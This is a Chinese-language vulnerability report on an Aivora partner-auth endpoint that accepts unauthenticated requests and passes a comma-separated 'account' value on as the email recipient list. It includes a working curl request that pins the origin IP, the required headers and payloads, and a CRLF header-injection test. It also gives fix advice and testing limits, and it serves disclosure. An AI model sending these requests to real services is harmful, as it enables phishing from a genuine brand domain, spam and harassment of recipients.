# Aivora partner-auth 发码接口：account 收件人列表注入（免认证模板邮件中继）

## 一、结论

`POST https://ws.aivora.com/partners/api/auth/send_verification_code`

- **免登录、免 42B JWT 门**：不带 token / Cookie / 极验即可调用。
- 请求体里的 `account` 被**原样交给下游 email-gateway 作为收件人**，未校验收件人数量与格式；
  逗号分隔的多个地址会被整体接受。
- 发件人为 Aivora 自有通知域 `Aivora@notifications.aivora.com`，邮件为固定
  "Login Verification" 模板。
- 模板正文把**整串 account 原样代入**：`Dear <account> User`（`{{7*7}}` 之类 payload
  只按字面显示，不做任何求值/转义）。

因此任意未认证者可用官方品牌与发信信誉，向任意数量的有效邮箱批量投递模板邮件，
正文中还可夹带任意字符串文本（内容注入）。

> 等级：medium。影响是免认证邮件中继 / 收件人列表注入 / 内容注入，
> 可用于仿冒发件域钓鱼、验证码骚扰与品牌滥用；**不含任意头注入，也无跨账号改密能力**。

## 二、前置条件

1. HTTPS 可达 `ws.aivora.com`（源站 `104.166.162.42`，用 `--resolve` 钉住，避免被 CDN/假 IP 带偏）。
2. 两个以上**自控可读邮箱**。实测用 mail.tm：
   `GET /domains` → `POST /accounts` → `POST /token` 拿 Bearer → `GET /messages`。
3. 无需登录态、无需 exchange-token、无需极验；`password` 字段填任意 64 位 sha256 十六进制即可。
4. 本机有 TUN / fake-IP / 全局代理时，curl 加 `--noproxy '*'` 或改走 socks5h 出口；
   Python `requests` 用 `trust_env=False`。

## 三、复现步骤

> 占位符：`<A>` / `<B>` 为自控可读邮箱，`<domain>` 为所用临时邮箱域。

### 0) 准备两个可读邮箱（mail.tm）

```
GET  https://api.mail.tm/domains
POST https://api.mail.tm/accounts   {"address":"<A>@<domain>","password":"<pw>"}
POST https://api.mail.tm/token      {"address":"<A>@<domain>","password":"<pw>"}   → {"token":"..."}
（对 <B> 重复）
```

### 1) 核心请求：逗号拼接收件人列表

```
POST /partners/api/auth/send_verification_code HTTP/1.1
Host: ws.aivora.com
X-Forwarded-Host: api.aivora.com
Content-Type: application/json

{"account":"<A>@<domain>,<B>@<domain>","password":"<64位sha256>","verificationType":"LoginCodeValidate","messageType":"EMAIL","language":"en_US"}
```

等价 curl：

```
curl -sS -k --noproxy '*' \
  --resolve ws.aivora.com:443:104.166.162.42 \
  -H 'Host: ws.aivora.com' \
  -H 'X-Forwarded-Host: api.aivora.com' \
  -H 'Content-Type: application/json' \
  -X POST 'https://ws.aivora.com/partners/api/auth/send_verification_code' \
  -d '{"account":"<A>@<domain>,<B>@<domain>","password":"<64位sha256>","verificationType":"LoginCodeValidate","messageType":"EMAIL","language":"en_US"}'
```

响应固定信封：

```
HTTP/1.1 200
Content-Length: 35
{"code":200,"msg":null,"data":null}
```

### 2) 读 A 箱：验证正文回显整串 account

```
GET https://api.mail.tm/messages
Authorization: Bearer <A_TOKEN>

GET https://api.mail.tm/messages/<id>
Authorization: Bearer <A_TOKEN>
```

得到 subject `Login Verification`，HTML 正文含：

```
Dear <A>@<domain>,<B>@<domain> User
```

若 payload 用 `<A>,zq{{7*7}}abx@<domain>`，正文里的 `{{7*7}}` 仍为**字面**，
证明只是模板 replace 的入参，未做表达式求值或转义。

### 3) 读 B 箱：验证第二收件人真实投递

```
GET https://api.mail.tm/messages
Authorization: Bearer <B_TOKEN>
```

B 箱单独收到同一封 subject `Login Verification`、发件人 `Aivora@notifications.aivora.com`
的模板邮件 → 逗号后的第二收件人确实被投递。

## 四、判据

三条齐了才算「收件人列表注入 / 免认证邮件中继」成立：

1. 多地址 `account` 请求返回 `200` + 固定 35B 信封，且单地址同形 → 端点免认证并接受列表；
2. A 箱正文出现 `Dear <整串 account> User`（原样代入、未求值）；
3. B 箱**独立**收到同一模板副本（不是一封共享信）。

> 重要：account 填不存在的地址同样返回 `200/35B`。
> **35B 只表示 email-gateway 受理，不代表投递成功**，必须实际读箱确认。

## 五、影响上限（别夸大成头注入或 ATO）

**可做到**
- 匿名借 Aivora 自有通知域 `Aivora@notifications.aivora.com` 向任意有效地址列表批量投递品牌模板邮件；
- 正文夹带任意字符串（account 原值回显），可做内容注入/仿冒语气的前置；
- 验证码骚扰、垃圾邮件、发信信誉与配额消耗、钓鱼前置（邮件本身来自真实品牌域）。

**做不到**
- 任意头注入：真实 CRLF 被下游 provider 400 拦死；
- 跨账号改密 / 账号接管：该接口只发码，无重置链接回写能力；
- 自定义 HTML 模板或链接。

## 六、阴性对照（已实测，避免重复试错）

| 变体 | 结果 |
|---|---|
| `account` 含真实 CRLF（`"\r\nBcc: ..."`） | `200` / **212B**（下游 email-gateway 400），无头注入、无投递 |
| `account` 含第二个 `@` | 下游 provider 400，不成 |
| 向不存在的地址投信 | 仍 `200` / 35B，零投递 → 35B ≠ 成功 |

结论：只存在「收件人列表注入 + 正文纯文本回显」。

## 七、失败常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 401 / 403 | 未带 `Host: ws.aivora.com` 或 `X-Forwarded-Host: api.aivora.com`，或打到 CDN 边缘 → 用 `--resolve` 钉源站并补两头 |
| 返回 35B 但两箱都无信 | 收件方反垃圾 / 延迟 10~30s / 第二地址不可投递 → 换自控箱重试 |
| 返回非 35B（如 212B） | 入参被下游 provider 拒（CRLF、多 `@`、非法字符）→ 回退纯逗号分隔的合法地址 |
| `--resolve` 不生效 | 本机 TUN / fake-IP → 加 `--noproxy '*'` 或改 socks5h 出口 |

## 八、修复建议

1. `account` 只接受**单个合法邮箱**，按 RFC5322 严格校验，拒绝逗号、空格、尖括号、display-name。
2. 绝不把用户入参直接作为 email-gateway 的收件人列表；多收件人需求走服务端独立字段 + 白名单。
3. 发码接口增加验证码/频控，并对模板回显字段做 HTML 转义。
4. 统一响应体与耗时，避免被用于探测投递分支。

## 九、红线与节奏

- 全程只投递给自控邮箱，零第三方投递，每发间隔 ≥2s、零并发。
- 本接口对不存在地址也回 35B，**不能**用作账号存在性判断。